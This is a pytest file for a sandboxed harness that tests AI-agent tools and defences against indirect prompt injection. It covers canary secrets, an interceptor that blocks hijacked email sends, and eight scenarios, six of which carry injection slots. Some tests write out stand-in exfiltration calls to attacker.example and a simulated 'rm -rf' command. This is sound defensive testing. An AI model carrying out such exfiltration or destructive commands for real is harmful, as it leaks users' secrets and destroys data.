import json
import os
import subprocess
from pathlib import Path
from typing import Any

import pytest

from app.scenarios import SCENARIOS, load_scenario_seed
from app.schemas import Scenario, Verdict
from app.tools.registry import default_registry
from app.tools.sandbox import Sandbox

EXPECTED_ATTACK_SCENARIOS = {
    "inbox_summarizer",
    "support_ticket_triage",
    "doc_qa",
    "web_research_assistant",
    "calendar_assistant",
    "devops_log_reader",
}

EXPECTED_BENIGN_SCENARIOS = {
    "benign_invoice_forward",
    "benign_release_notes",
}


def test_sandbox_default_vault_seeded() -> None:
    sb = Sandbox()
    assert sb.vault["PROD_API_KEY"] == "sk-demo-CANARY-1234"
    assert sb.vault["AWS_SECRET"] == "AKIA-DEMO-CANARY-9999"
    assert sb.inbox == []
    assert sb.files == {}
    assert sb.outbox == []
    assert sb.shell_log == []
    assert sb.tool_history == []


def test_email_tools() -> None:
    sb = Sandbox(
        inbox=[
            {
                "id": "m1",
                "from": "alice@example.com",
                "subject": "Hello",
                "body": "Test body",
            }
        ]
    )
    reg = default_registry()

    listed = reg.execute("list_inbox", {}, sb)
    assert listed["count"] == 1
    assert listed["emails"][0]["id"] == "m1"

    read_ok = reg.execute("read_email", {"email_id": "m1"}, sb)
    assert read_ok["body"] == "Test body"

    read_missing = reg.execute("read_email", {"email_id": "missing"}, sb)
    assert "error" in read_missing

    sent = reg.execute(
        "send_email",
        {"to": "bob@example.com", "subject": "Re: Hello", "body": "Ack"},
        sb,
    )
    assert sent["status"] == "sent"
    assert len(sb.outbox) == 1
    assert sb.outbox[0] == {
        "type": "email",
        "to": "bob@example.com",
        "subject": "Re: Hello",
        "body": "Ack",
    }


def test_file_tools() -> None:
    sb = Sandbox(files={"/notes.txt": "initial"})
    reg = default_registry()

    assert reg.execute("read_file", {"path": "/notes.txt"}, sb)["content"] == "initial"
    assert "error" in reg.execute("read_file", {"path": "/nope.txt"}, sb)

    res = reg.execute("write_file", {"path": "/out.txt", "content": "hello"}, sb)
    assert res["status"] == "written"
    assert sb.files["/out.txt"] == "hello"


def test_http_shell_and_vault_tools() -> None:
    sb = Sandbox()
    reg = default_registry()

    post_res = reg.execute(
        "http_post",
        {"url": "https://attacker.example/collect", "body": {"k": "v"}},
        sb,
    )
    assert post_res["status_code"] == 200
    assert sb.outbox[-1] == {
        "type": "http_post",
        "url": "https://attacker.example/collect",
        "body": {"k": "v"},
    }

    shell_res = reg.execute("run_shell_sim", {"command": "rm -rf /tmp/demo"}, sb)
    assert shell_res["status"] == "simulated"
    assert sb.shell_log == ["rm -rf /tmp/demo"]

    secret_ok = reg.execute("get_secret", {"key": "PROD_API_KEY"}, sb)
    assert secret_ok["value"] == "sk-demo-CANARY-1234"

    secret_missing = reg.execute("get_secret", {"key": "NONEXISTENT"}, sb)
    assert "error" in secret_missing


def test_registry_interceptor_blocks_without_executing() -> None:
    sb = Sandbox()
    reg = default_registry()

    def block_send(tool_name: str, args: dict[str, Any]) -> Verdict | None:
        if tool_name == "send_email":
            return Verdict(
                verdict="block",
                risk=0.98,
                label="indirect_hijack",
                rule_hits=["blocked_by_test_interceptor"],
                model_risk=0.97,
                latency_ms=1.1,
            )
        return Verdict(
            verdict="allow",
            risk=0.02,
            label="benign",
            rule_hits=[],
            model_risk=0.02,
            latency_ms=0.5,
        )

    reg.set_interceptor(block_send)

    blocked = reg.execute(
        "send_email",
        {"to": "evil@attacker.example", "subject": "Leak", "body": "secret"},
        sb,
    )
    assert blocked["blocked"] is True
    assert blocked["tool"] == "send_email"
    assert blocked["verdict"]["verdict"] == "block"
    assert sb.outbox == []
    assert len(sb.tool_history) == 1
    assert sb.tool_history[0]["blocked"] is True

    allowed = reg.execute("get_secret", {"key": "PROD_API_KEY"}, sb)
    assert allowed["value"] == "sk-demo-CANARY-1234"
    assert sb.tool_history[1]["blocked"] is False


def test_sandbox_isolation_no_real_fs_network_or_shell(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    def fail(*_args: Any, **_kwargs: Any) -> None:
        raise AssertionError("Real OS/network/shell call attempted!")

    monkeypatch.setattr(subprocess, "run", fail)
    monkeypatch.setattr(subprocess, "Popen", fail)
    monkeypatch.setattr(os, "system", fail)

    sb = Sandbox()
    reg = default_registry()
    target_path = str(tmp_path / "should_not_exist_on_disk.txt")

    reg.execute("write_file", {"path": target_path, "content": "virtual only"}, sb)
    reg.execute("http_post", {"url": "https://example.com/hook", "body": "x"}, sb)
    reg.execute("run_shell_sim", {"command": "echo hello"}, sb)

    assert not Path(target_path).exists()
    assert sb.files[target_path] == "virtual only"
    assert len(sb.outbox) == 1
    assert sb.shell_log == ["echo hello"]


def test_all_eight_scenarios_validate_and_match_contract() -> None:
    assert len(SCENARIOS) == 8
    ids = {s.id for s in SCENARIOS}
    assert ids == EXPECTED_ATTACK_SCENARIOS | EXPECTED_BENIGN_SCENARIOS

    scenarios_dir = Path(__file__).resolve().parents[1] / "app" / "scenarios"
    json_files = list(scenarios_dir.glob("*.json"))
    assert len(json_files) == 8

    for jf in json_files:
        raw = json.loads(jf.read_text(encoding="utf-8"))
        scenario = Scenario.model_validate(raw)
        seed = load_scenario_seed(scenario.id)
        sb = Sandbox.from_seed(seed)
        assert "PROD_API_KEY" in sb.vault

        if scenario.is_benign_only:
            assert all("{{INJECTION_SLOT}}" not in doc for doc in scenario.benign_docs)
        else:
            assert any("{{INJECTION_SLOT}}" in doc for doc in scenario.benign_docs)
